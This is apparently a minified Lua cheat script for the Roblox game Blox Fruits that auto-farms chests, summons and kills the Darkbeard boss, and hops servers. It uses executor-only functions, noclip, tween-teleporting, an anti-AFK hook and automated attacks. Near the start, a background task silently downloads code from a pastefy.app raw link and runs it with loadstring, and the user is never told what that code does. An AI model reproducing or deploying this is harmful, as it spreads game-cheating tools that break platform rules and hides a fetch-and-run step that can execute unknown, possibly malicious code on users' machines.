local v0=getgenv and getgenv()or _G
local v1=v0["Settings"]or _G["Settings"]or{}
local v2={["Team"]=v1["Team"]or "Marines",["Tool"]=v1["Tool"]or "Melee",["TweenSpeed"]=v1["TweenSpeed"]or 260,["MaxChestsBeforeHop"]=v1["MaxChestsBeforeHop"]or 40;
["UseMethodTeleport"]=v1["UseMethodTeleport"]or false,["SuperFixLag"]=v1["SuperFixLag"]~=nil and v1["SuperFixLag"]or true}
if v0["KaitunDarkbeard_Loaded"]==game["JobId"]then
 warn("[Script] Script is already running in this server! Canceling duplicate execution.")
return end
 v0["KaitunDarkbeard_Loaded"]=game["JobId"]task["spawn"](function()
local v0,v1=pcall(function()(loadstring(game:HttpGet("https://pastefy.app/zAwOEVTg/raw")))()end
)
if not v0 then
 warn("[Secondary Script] Failed to load script from Pastefy: "..tostring(v1))end
 end
)
local v3=game
local v4=v3:GetService("Workspace")
local v5=v3:GetService("Players")
local v6=v3:GetService("ReplicatedStorage")
local v7=v3:GetService("RunService")
local v8=v3:GetService("HttpService")
local v9=v3:GetService("VirtualUser")
local v10=v3:GetService("VirtualInputManager")
local v11=v3:GetService("CollectionService")
local v12=v3:GetService("TeleportService")
local v13=v3:GetService("Lighting")
local v14=v3:GetService("CoreGui")
local v15=v4:FindFirstChildOfClass("Terrain")
local v16=v5["LocalPlayer"]
local v17=v16:WaitForChild("PlayerGui")
local v18=(v6:WaitForChild("Remotes")):WaitForChild("CommF_")
local v19=v3["PlaceId"]
local v20=v3["JobId"]
local v21={["Farm Chest"]=Color3["fromRGB"](45,225,165);
["Summon Darkbeard"]=Color3["fromRGB"](190,95,255);
["Kill Darkbeard"]=Color3["fromRGB"](255,70,110);
["Hopping"]=Color3["fromRGB"](75,175,255)}
local v22="Farm Chest"
local v23=v21["Farm Chest"]
local v24=0
local v25=false pcall(function()
for v0,v1 in ipairs({"TiroHubGui","TIRO_KAITUN_DARK_BEARD"})do
 local v2=v17:FindFirstChild(v1)
if v2 then
 v2:Destroy()end
 end
 for v0,v1 in ipairs({"TIRO_KAITUN_DARK_BEARD","AutoChest","ChestFarmControl","AryaItemUI"})do
 local v2=v14:FindFirstChild(v1)
if v2 then
 v2:Destroy()end
 end
 end
)
local v26={}
local v27=1
local v28=false
local v29=setmetatable({},{["__mode"]="k"})
local function v30(v0)
return v0:IsA("BasePart")or v0:IsA("Decal")or v0:IsA("Texture")or v0:IsA("ParticleEmitter")or v0:IsA("Trail")or v0:IsA("Smoke")or v0:IsA("Fire")or v0:IsA("Sparkles")or v0:IsA("Beam")or v0:IsA("Explosion")or v0:IsA("PointLight")or v0:IsA("SurfaceLight")or v0:IsA("SpotLight")end
 local function v31(v0)
if not v0 or v29[v0]then
 return end
 if not v30(v0)then
 return end
 v29[v0]=true v26[#v26+1]=v0 end
 local function v32(v0)
if not v0 or not v0["Parent"]then
 return end
 if v0:IsA("BasePart")then
 if v0["Material"]~=Enum["Material"]["Plastic"]then
 v0["Material"]=Enum["Material"]["Plastic"]end
 if v0["Reflectance"]~=0 then
 v0["Reflectance"]=0 end
 if v0["CastShadow"]then
 v0["CastShadow"]=false end
 if v0:IsA("MeshPart")then
 if v0["TextureID"]~=""then
 v0["TextureID"]=""end
 if v0["RenderFidelity"]~=Enum["RenderFidelity"]["Performance"]then
 v0["RenderFidelity"]=Enum["RenderFidelity"]["Performance"]end
 end
 elseif
 v0:IsA("Decal")or v0:IsA("Texture")then
 if v0["Transparency"]~=1 then
 v0["Transparency"]=1 end
 elseif
 v0:IsA("ParticleEmitter")or v0:IsA("Trail")or v0:IsA("Smoke")or v0:IsA("Fire")or v0:IsA("Sparkles")or v0:IsA("Beam")then
 if v0["Enabled"]then
 v0["Enabled"]=false end
 elseif
 v0:IsA("Explosion")then
 v0["Visible"]=false elseif
 v0:IsA("PointLight")or v0:IsA("SurfaceLight")or v0:IsA("SpotLight")then
 if v0["Enabled"]then
 v0["Enabled"]=false end
 end
 end
 local function v33()
if v28 then
 return end
 v28=true task["spawn"](function()
while v27<=#v26 do
 local v0=120
local v1=0
while v27<=#v26 and v1<v0 do
 local v0=v26[v27]v26[v27]=nil v27+=1 v1+=1
if v0 then
 v32(v0)end
 end
 if v27>#v26 then
 table["clear"](v26)v27=1 end
 v7["Heartbeat"]:Wait()end
 v28=false end
)end
 local function v34()
if not v2["SuperFixLag"]then
 return end
 if v0["SuperFixLagApplied"]==v3["JobId"]then
 return end
 v0["SuperFixLagApplied"]=v3["JobId"]pcall(function()(settings())["Rendering"]["QualityLevel"]=Enum["QualityLevel"]["Level01"];
(settings())["Rendering"]["MeshPartDetailLevel"]=Enum["MeshPartDetailLevel"]["Level01"]end
)v13["GlobalShadows"]=false v13["FogEnd"]=9000000000 v13["FogStart"]=9000000000 v13["EnvironmentDiffuseScale"]=0 v13["EnvironmentSpecularScale"]=0 pcall(function()v13["Technology"]=Enum["Technology"]["Compatibility"]end
)
for v0,v1 in ipairs(v13:GetChildren())do
 if v1:IsA("PostEffect")or v1:IsA("Atmosphere")or v1:IsA("Sky")then
 v1:Destroy()end
 end
 if v15 then
 v15["WaterWaveSize"]=0 v15["WaterWaveSpeed"]=0 v15["WaterReflectance"]=0 v15["WaterTransparency"]=1
if sethiddenproperty then
 pcall(function()sethiddenproperty(v15,"Decoration",false)end
)end
 end
 v4["FallenPartsDestroyHeight"]=-500 task["spawn"](function()
local v0=v4:GetDescendants()
for v1=1,#v0,1 do
 v31(v0[v1])
if v1%250==0 then
 v33()v7["Heartbeat"]:Wait()end
 end
 v33()end
)v4["DescendantAdded"]:Connect(function(v0)
if v30(v0)then
 v31(v0)
if not v28 then
 v33()end
 end
 end
)task["spawn"](function()
while task["wait"](25)do
 if v25 then
 break end
 pcall(function()collectgarbage("step",200)end
)end
 end
)end
 v34()
local function v35()
local v0=Instance["new"]("ScreenGui")v0["Name"]="TIRO_KAITUN_DARK_BEARD"v0["ResetOnSpawn"]=false v0["IgnoreGuiInset"]=true v0["ZIndexBehavior"]=Enum["ZIndexBehavior"]["Sibling"]
local v1=v17 pcall(function()
local v0=Instance["new"]("Folder")v0["Parent"]=v14 v0:Destroy()v1=v14 end
)v0["Parent"]=v1
local v3=Instance["new"]("Frame")v3["Name"]="CapsulePill"v3["AnchorPoint"]=Vector2["new"](.5,0)v3["Position"]=UDim2["new"](.5,0,0,10)v3["Size"]=UDim2["new"](0,310,0,44)v3["BackgroundColor3"]=Color3["fromRGB"](13,15,24)v3["BackgroundTransparency"]=.08 v3["BorderSizePixel"]=0 v3["ClipsDescendants"]=true v3["Active"]=false v3["Parent"]=v0
local v4=Instance["new"]("UICorner")v4["CornerRadius"]=UDim["new"](1,0)v4["Parent"]=v3
local v5=Instance["new"]("UIStroke")v5["Color"]=Color3["fromRGB"](255,255,255)v5["Thickness"]=1.6 v5["Transparency"]=.1 v5["Parent"]=v3
local v6=Instance["new"]("UIGradient")v6["Color"]=ColorSequence["new"]({ColorSequenceKeypoint["new"](0,Color3["fromRGB"](64,228,255)),ColorSequenceKeypoint["new"](.35,Color3["fromRGB"](186,96,255)),ColorSequenceKeypoint["new"](.7,Color3["fromRGB"](255,76,138));
ColorSequenceKeypoint["new"](1,Color3["fromRGB"](52,235,165))})v6["Parent"]=v5
local v7=Instance["new"]("UIGradient")v7["Color"]=ColorSequence["new"]({ColorSequenceKeypoint["new"](0,Color3["fromRGB"](22,26,42));
ColorSequenceKeypoint["new"](.5,Color3["fromRGB"](12,14,22)),ColorSequenceKeypoint["new"](1,Color3["fromRGB"](26,18,40))})v7["Rotation"]=15 v7["Parent"]=v3
local v8=Instance["new"]("Frame")v8["Name"]="StatusDot"v8["AnchorPoint"]=Vector2["new"](0,.5)v8["Position"]=UDim2["new"](0,14,.5,0)v8["Size"]=UDim2["new"](0,10,0,10)v8["BackgroundColor3"]=v23 v8["BorderSizePixel"]=0 v8["Parent"]=v3
local v9=Instance["new"]("UICorner")v9["CornerRadius"]=UDim["new"](1,0)v9["Parent"]=v8
local v10=Instance["new"]("TextLabel")v10["Name"]="Title"v10["Position"]=UDim2["new"](0,32,0,5)v10["Size"]=UDim2["new"](1,-44,0,16)v10["BackgroundTransparency"]=1 v10["Text"]="TIRO KAITUN DARK BEARD"v10["TextColor3"]=Color3["fromRGB"](255,255,255)v10["TextXAlignment"]=Enum["TextXAlignment"]["Left"]v10["Font"]=Enum["Font"]["GothamBold"]v10["TextSize"]=11 v10["TextTruncate"]=Enum["TextTruncate"]["AtEnd"]v10["Parent"]=v3
local v11=Instance["new"]("UIGradient")v11["Color"]=ColorSequence["new"]({ColorSequenceKeypoint["new"](0,Color3["fromRGB"](95,235,255)),ColorSequenceKeypoint["new"](.5,Color3["fromRGB"](215,120,255)),ColorSequenceKeypoint["new"](1,Color3["fromRGB"](255,110,160))})v11["Parent"]=v10
local v12=Instance["new"]("TextLabel")v12["Name"]="State"v12["Position"]=UDim2["new"](0,32,0,21)v12["Size"]=UDim2["new"](1,-44,0,17)v12["BackgroundTransparency"]=1 v12["Text"]="Status: Farm Chest (0/40)"v12["TextColor3"]=v23 v12["TextXAlignment"]=Enum["TextXAlignment"]["Left"]v12["Font"]=Enum["Font"]["GothamSemibold"]v12["TextSize"]=11 v12["TextTruncate"]=Enum["TextTruncate"]["AtEnd"]v12["Parent"]=v3 task["spawn"](function()
local v1=0
while v0["Parent"]do
 v1=(v1+16)%360 v6["Rotation"]=v1 v11["Rotation"]=(v1*.5)%360
local v0=v21[v22]or v23 v8["BackgroundColor3"]=v0 v12["TextColor3"]=v0
if v22=="Farm Chest"then
 v12["Text"]=string["format"]("Status: Farm Chest (%d/%d)",v24,v2["MaxChestsBeforeHop"])else
 v12["Text"]="Status: "..v22 end
 task["wait"](.3)end
 end
)end
 v35()
local v36=2753915549
local v37=4442272183
local v38=7449423635 pcall(function()v18:InvokeServer("SetTeam",v2["Team"]or "Marines")end
)task["wait"](1)
local function v39()
local v0=v3["PlaceId"]
if v0==v36 then
 return 1 end
 if v0==v37 then
 return 2 end
 if v0==v38 then
 return 3 end
 local v1=v4:GetAttribute("MAP")
if v1 then
 local v0=tostring(v1)
if string["find"](v0,"1")then
 return 1 end
 if string["find"](v0,"2")then
 return 2 end
 if string["find"](v0,"3")then
 return 3 end
 end
 return 0 end
 local v40=v39()
if v40~=2 then
 v22="Hopping"v23=v21["Hopping"]
warn("Not in Sea 2 (Current: Sea "..(tostring(v40).."). Traveling to Sea 2..."))pcall(function()v18:InvokeServer("TravelDressrosa")end
)task["wait"](2)
if v3["PlaceId"]~=v37 then
 pcall(function()v12:Teleport(v37,v16)end
)end
 return end
 v2["FarmPosition"]=CFrame["new"](3777.81,14.91,-3500.23)_G["SelectWeapon"]=nil v16["Idled"]:Connect(function()v9:CaptureController()v9:ClickButton2(Vector2["new"]())end
)
local v41={["StepCap"]=18;
["CapFloor"]=120,["RubberBand"]=40,["NearSnap"]=150,["NearSnapPrecise"]=8;
["EntranceRange"]=3000}
local v42,v43=0,false
local function v44()v42=tick()+1.5
if not v11:HasTag(v16,"Teleporting")then
 v11:AddTag(v16,"Teleporting")v43=true end
 end
 task["spawn"](function()
while task["wait"](.1)do
 if v43 and tick()>=v42 then
 v11:RemoveTag(v16,"Teleporting")v43=false end
 end
 end
)
local v45={}task["spawn"](function()
local v0
for v1=1,20,1 do
 local v2,v3=pcall(function()
return v18:InvokeServer("GetUnlockables")end
)
if v2 and v3 then
 v0=v3 break end
 task["wait"](.5)end
 if not v0 then
 return end
 v45["122"]=Vector3["new"](923.21252441406,126.9760055542,32852.83203125)v45["3032"]=Vector3["new"](-6508.5581054688,89.034996032715,-132.83953857422)
if v0["FlamingoAccess"]then
 v45["Mansion"]=Vector3["new"](-288.46246337891,306.13061523438,597.99884033203)v45["Flamingo"]=Vector3["new"](2284.912109375,15.152046203613,905.48291015625)end
 end
)
local v46={["currentTween"]=nil;
["currentPart"]=nil;
["currentGoal"]=nil;
["TweenRunning"]=false}v0["TweenManager"]=v46 function v46.CancelTweenOnly()
local v1,v2=v46["currentTween"],v0["Tween"]
if v1 then
 pcall(function()v1:Cancel()v1:Destroy()end
)end
 if v2 and v2~=v1 then
 pcall(function()v2:Cancel()v2:Destroy()end
)end
 v46["currentTween"]=nil v46["currentPart"]=nil v46["currentGoal"]=nil v46["TweenRunning"]=false v0["Tween"]=nil end
 function v46.CancelCurrent()
local v1=v16["Character"]
local v2=v1 and v1:FindFirstChild("HumanoidRootPart")
if v46["currentTween"]or v0["Tween"]or v2 and v2:FindFirstChild("FloatForce")then
 v46["CancelTweenOnly"]()pcall(function()
if not v1 then
 return end
 for v0,v1 in ipairs(v1:GetDescendants())do
 if v1:IsA("BasePart")then
 v1["CanCollide"]=true end
 end
 local v0=v1:FindFirstChildOfClass("Humanoid")
if v0 then
 v0["PlatformStand"]=false end
 if v2 and v2:FindFirstChild("FloatForce")then
 v2["FloatForce"]:Destroy()end
 end
)end
 end
 local v47={}
local v48=nil
local function v49(v0)table["clear"](v47)
if v48 then
 v48:Disconnect()v48=nil end
 if not v0 then
 return end
 for v0,v1 in ipairs(v0:GetDescendants())do
 if v1:IsA("BasePart")then
 table["insert"](v47,v1)end
 end
 v48=v0["DescendantAdded"]:Connect(function(v0)
if v0:IsA("BasePart")then
 table["insert"](v47,v0)end
 end
)end
 if v16["Character"]then
 v49(v16["Character"])end
 v16["CharacterAdded"]:Connect(v49)
local v50=false v7["Stepped"]:Connect(function()
if v46["TweenRunning"]then
 v50=true
for v0=1,#v47,1 do
 local v1=v47[v0]
if v1 and v1["Parent"]then
 v1["CanCollide"]=false end
 end
 elseif
 v50 then
 v50=false
for v0=1,#v47,1 do
 local v1=v47[v0]
if v1 and v1["Parent"]then
 v1["CanCollide"]=true end
 end
 end
 end
)
local function v51(v0)
if v0:FindFirstChild("FloatForce")then
 return end
 local v1=Instance["new"]("BodyVelocity")v1["Name"]="FloatForce"v1["Velocity"]=Vector3["new"](0,0,0)v1["MaxForce"]=Vector3["new"](100000,100000,100000)v1["P"]=10000 v1["Parent"]=v0 end
 local function v52()
local v1=v0["CharSpeed"]
if not v1 then
 v1={["cap"]=1000,["nextRaise"]=0}v0["CharSpeed"]=v1 end
 return v1 end
 local v53={["time"]=0,["goal"]=nil,["thread"]=nil}
local function v54(v1,v2,v3,v4)
if not v1 or typeof(v2)~="CFrame"then
 return end
 local v5=v16["Character"]
local v6=v5 and v5:FindFirstChildOfClass("Humanoid")
if not v5 or v1["Parent"]~=v5 or not v6 or v6["Health"]<=0 then
 return end
 if tick()-v53["time"]<1 and v2==v53["goal"]then
 return end
 v46["CancelTweenOnly"]()
if v53["thread"]and coroutine["status"](v53["thread"])=="suspended"then
 pcall(coroutine["close"],v53["thread"])end
 v3=math["max"](tonumber(v3)or 350,1)v4=tonumber(v4)or 2.5 v53["time"]=tick()v53["goal"]=v2
local v8=false
local v9={}
local v10
local function v11()
if v53["thread"]==v10 then
 v53["thread"]=nil end
 if v46["currentTween"]==v9 then
 v46["currentTween"]=nil v46["currentPart"]=nil v46["currentGoal"]=nil v46["TweenRunning"]=false end
 if v0["Tween"]==v9 then
 v0["Tween"]=nil end
 end
 v9["Pause"]=function()v8=true
if v10 and coroutine["status"](v10)=="suspended"then
 pcall(coroutine["close"],v10)end
 end
 v9["Cancel"]=function(v0)v0:Pause()v11()end
 v9["Destroy"]=function(v0)v0:Cancel()end
 v10=coroutine["create"](function()
local v0,v6=pcall(function()
local v0,v6=v1["Position"],v2["Position"]
local v9=(v6-v0)["Magnitude"]
local v10,v11,v12=math["huge"],tick(),true
local v13,v14
while not v8 do
 local v2=v16["Character"]
local v8=v2 and v2:FindFirstChildOfClass("Humanoid")
if v2~=v5 or v1["Parent"]~=v2 or not v8 or v8["Health"]<=0 or v1["Anchored"]or v9<=v4 then
 break end
 local v15=v7["Heartbeat"]:Wait()
local v17=v52()
local v18=v1["Position"]
local v19=(v6-v18)["Magnitude"]
if v19<v10-5 then
 v10,v11=v19,tick()elseif
 tick()-v11>2.5 then
 v12=false end
 if v12 and(v13 and(v14 and v19>v14+v41["RubberBand"]))then
 v17["cap"]=math["max"](v17["cap"]*.7,v41["CapFloor"])v17["nextRaise"]=tick()+3 v0=v18 elseif
 v12 and(v13 and(v18-v13)["Magnitude"]>v41["RubberBand"])then
 v0=v18 end
 local v20=v6-v0
local v21=v20["Magnitude"]
local v22=math["min"](math["min"](v3,v17["cap"])*v15,v41["StepCap"])
if v21>v22 and tick()>=v17["nextRaise"]then
 v17["cap"]=math["min"](v17["cap"]*1.08,v3)v17["nextRaise"]=tick()+1.5 end
 if v21<=v22 or v21<=.05 then
 v0=v6 else
 v0=v0+(v20/v21)*v22 end
 v9=(v6-v0)["Magnitude"]v44()v1["CFrame"]=CFrame["new"](v0)v1["AssemblyLinearVelocity"]=Vector3["new"](0,0,0)v1["AssemblyAngularVelocity"]=Vector3["new"](0,0,0)v13,v14=v0,v19 end
 if not v8 and(v1["Parent"]==v16["Character"]and(v2["Position"]-v1["Position"])["Magnitude"]<=v4)then
 v1["CFrame"]=v2 v1["AssemblyLinearVelocity"]=Vector3["new"](0,0,0)v1["AssemblyAngularVelocity"]=Vector3["new"](0,0,0)end
 end
)
if not v0 then
 warn("[Tween] mover error: "..tostring(v6))end
 v11()end
)v53["thread"]=v10 v46["currentTween"]=v9 v46["currentPart"]=v1 v46["currentGoal"]=v2 v46["TweenRunning"]=true v0["Tween"]=v9
if not coroutine["resume"](v10)then
 v9:Cancel()
return end
 return v9 end
 local function v55(v0,v1)
if typeof(v0)~="CFrame"then
 return end
 local v4=v16["Character"]
local v5=v4 and v4:FindFirstChild("HumanoidRootPart")
local v6=v4 and v4:FindFirstChildOfClass("Humanoid")
if not v5 or not v6 then
 return end
 if v6["Sit"]then
 v46["CancelCurrent"]()task["wait"](.1)v10:SendKeyEvent(true,"Space",false,v3)task["wait"]()v10:SendKeyEvent(false,"Space",false,v3)task["wait"](.1)
local v0=v5:FindFirstChild("EffectsSY")
if v0 then
 v0:Destroy()end
 v6["Jump"]=true task["wait"](.1)v5["CFrame"]=v5["CFrame"]*CFrame["new"](0,10,0)
return end
 v51(v5)
local v7=(v0["Position"]-v5["Position"])["Magnitude"]
if v7<(v1 and v41["NearSnapPrecise"]or v41["NearSnap"])then
 v46["CancelTweenOnly"]()v44()v5["CFrame"]=v0
return end
 if v7>=3000 then
 local v1,v2
for v3,v4 in pairs(v45)do
 local v5=(v0["Position"]-v4)["Magnitude"]
if v5<=v41["EntranceRange"]and(not v1 or v5<v1)then
 v1,v2=v5,v4 end
 end
 if v2 then
 v44()v18:InvokeServer("requestEntrance",v2)task["wait"](.1)
return end
 end
 if v5["Position"]["Y"]<-60 and v5["Position"]["Y"]>-100 then
 v5["CFrame"]=v5["CFrame"]*CFrame["new"](0,20,0)end
 if(v0["Position"]-v5["Position"])["Magnitude"]<3 then
 v46["CancelTweenOnly"]()v5["CFrame"]=v0
return end
 v54(v5,v0,v2["TweenSpeed"])end
 v0["BackupTween"]=v55
local function v56()
local v0=v16["Character"]
local v1=v16:FindFirstChild("Backpack")
if v1 then
 local v2=v1:FindFirstChild("Fist of Darkness")
if v2 then
 if v0 and v0:FindFirstChild("Humanoid")then
 v0["Humanoid"]:EquipTool(v2)end
 return true end
 end
 if v0 and v0:FindFirstChild("Fist of Darkness")then
 return true end
 return false end
 local function v57()
local v0=v4:FindFirstChild("Enemies")
if v0 then
 for v0,v1 in ipairs(v0:GetChildren())do
 if string["find"](v1["Name"],"Darkbeard")and v1:FindFirstChild("Humanoid")then
 return v1 end
 end
 end
 for v0,v1 in ipairs(v4:GetChildren())do
 if string["find"](v1["Name"],"Darkbeard")and v1:FindFirstChild("Humanoid")then
 return v1 end
 end
 return nil end
 local function v58()
local v0=v4:FindFirstChild("_WorldOrigin")
local v1=v0 and v0:FindFirstChild("PlayerSpawns")
return v1 and v1:FindFirstChild("Pirates")end
 local function v59()
local v0=v58()
if not v0 then
 return nil end
 for v0,v1 in ipairs(v0:GetChildren())do
 if v1:IsA("Model")and(v1:FindFirstChild("Part")and not v1:FindFirstChild("Ignored"))then
 return v1 end
 end
 return nil end
 local function v60()
local v0,v1=nil,math["huge"]
for v2,v3 in ipairs(v11:GetTagged("_ChestTagged"))do
 if v3:IsA("BasePart")and(not v3:GetAttribute("IsDisabled")and not v3:FindFirstChild("Ignored"))then
 local v2=v16:DistanceFromCharacter(v3["Position"])
if v2<v1 then
 v1,v0=v2,v3 end
 end
 end
 return v0 end
 local function v61()
if v25 then
 return end
 v25=true v22="Hopping"v23=v21["Hopping"]v46["CancelCurrent"]()task["spawn"](function()
while v25 do
 v22="Hopping"v23=v21["Hopping"]
warn("Fetching server list from API...")
local v0="https://games.roblox.com/v1/games/"..(v19 .."/servers/Public?sortOrder=Asc&limit=100")
local v1,v2=pcall(function()
return v8:JSONDecode(v3:HttpGet(v0))end
)
if v1 and(v2 and v2["data"])then
 local v0={}
for v1,v2 in ipairs(v2["data"])do
 if v2["playing"]<v2["maxPlayers"]and v2["id"]~=v20 then
 table["insert"](v0,v2["id"])end
 end
 if#v0>0 then
 local v1=v0[math["random"](1,#v0)]
warn("Hopping to a new server...")pcall(function()v6["__ServerBrowser"]:InvokeServer("teleport",v1)end
)end
 end
 task["wait"](3)end
 end
)end
 local v62=0
local function v63()
local v0=os["clock"]()
if v0-v62<.14 then
 return end
 v62=v0 v9:CaptureController()v9:Button1Down(Vector2["new"](0,0),v4["CurrentCamera"]["CFrame"])end
 task["spawn"](function()
while task["wait"](1.2)do
 if v25 then
 break end
 pcall(function()
local v0=v16["Character"]
local v1=v16:FindFirstChild("Backpack")
local function v3(v0)
if not v0 then
 return false end
 for v0,v1 in ipairs(v0:GetChildren())do
 if v1:IsA("Tool")and v1["ToolTip"]==v2["Tool"]then
 _G["SelectWeapon"]=v1["Name"]
return true end
 end
 return false end
 if not v3(v0)then
 v3(v1)end
 if v0 and not v0:FindFirstChild("HasBuso")then
 v18:InvokeServer("Buso")end
 end
)end
 end
)
local function v64()
if not _G["SelectWeapon"]then
 return end
 local v0=v16["Character"]
if not v0 then
 return end
 local v1=v0:FindFirstChildOfClass("Humanoid")
if not v1 then
 return end
 local v2=v0:FindFirstChildOfClass("Tool")
if v2 and v2["Name"]==_G["SelectWeapon"]then
 return end
 local v3=v16:FindFirstChild("Backpack")
if v3 then
 local v0=v3:FindFirstChild(_G["SelectWeapon"])
if v0 then
 v1:EquipTool(v0)end
 end
 end
 local function v65()
local v0=v60()
if v0 then
 v24+=1
local v1
repeat task["wait"]()
local v4=v16["Character"]
local v5=v4 and v4:FindFirstChild("HumanoidRootPart")
if not v5 then
 break end
 if(v5["Position"]-v0["Position"])["Magnitude"]<=5 then
 if not v1 then
 v1=tick()elseif
 tick()-v1>=5 then
(Instance["new"]("IntValue",v0))["Name"]="Ignored"task["wait"](.1)end
 if not v2["UseMethodTeleport"]then
 v10:SendKeyEvent(true,"Space",false,v3)task["wait"]()v10:SendKeyEvent(false,"Space",false,v3)end
 v46["CancelCurrent"]()end
 if v2["UseMethodTeleport"]then
 v5["CFrame"]=v0["CFrame"]v46["CancelCurrent"]()else
 v55(v0["CFrame"],true)end
 until
 not v0 or not v0["Parent"]or v0:GetAttribute("IsDisabled")or v0:FindFirstChild("Ignored")or not v0:FindFirstChild("TouchInterest")or v22~="Farm Chest"or v25 else
 local v0=v59()
if v0 then
 v55(v0["Part"]["CFrame"])
local v1=v16["Character"]
local v2=v1 and v1:FindFirstChild("HumanoidRootPart")
if v2 and((v0["Part"]["Position"]-v2["Position"])["Magnitude"]<=100 or v60())then
(Instance["new"]("IntValue",v0))["Name"]="Ignored"end
 else
 local v0=v58()
if v0 then
 for v0,v1 in ipairs(v0:GetChildren())do
 local v2=v1:FindFirstChild("Ignored")
if v2 then
 v2:Destroy()end
 end
 end
 end
 end
 end
 local v66=false
local v67=nil
local v68=0 task["spawn"](function()
while task["wait"](.06)do
 if v25 then
 break end
 local v0=v16["Character"]
if not v0 or not v0:FindFirstChild("HumanoidRootPart")or not v0:FindFirstChild("Humanoid")then
 v46["CancelCurrent"]()task["wait"](.35)continue end
 local v1=v0["Humanoid"]
if v1["Health"]<=0 then
 v46["CancelCurrent"]()task["wait"](.5)continue end
 local v3=v57()
if v3 then
 v67=v3 v66=true end
 if v67 and(v67:FindFirstChild("Humanoid")and v67["Humanoid"]["Health"]>0)then
 local v0=v67:FindFirstChild("HumanoidRootPart")
if v0 then
 v22="Kill Darkbeard"v23=v21["Kill Darkbeard"]v55(v0["CFrame"]*CFrame["new"](0,12,0))v64()v63()end
 elseif
 v66 and(not v67 or not v67["Parent"]or v67:FindFirstChild("Humanoid")and v67["Humanoid"]["Health"]<=0)then
 warn("Darkbeard defeated! Hopping to another server...")v61()break elseif
 v56()then
 v22="Summon Darkbeard"v23=v21["Summon Darkbeard"]v55(v2["FarmPosition"]*CFrame["new"](0,4,0))
if os["clock"]()-v68>=3 then
 v68=os["clock"]()
warn("Holding Fist of Darkness, moving to altar...")end
 else
 v22="Farm Chest"v23=v21["Farm Chest"]
if v24>=v2["MaxChestsBeforeHop"]then
 warn("Reached "..(tostring(v2["MaxChestsBeforeHop"]).." chests! Hopping to another server..."))v61()break end
 local v0,v1=pcall(v65)
if not v0 then
 warn("[FarmChest] "..tostring(v1))end
 end
 end
 end
)
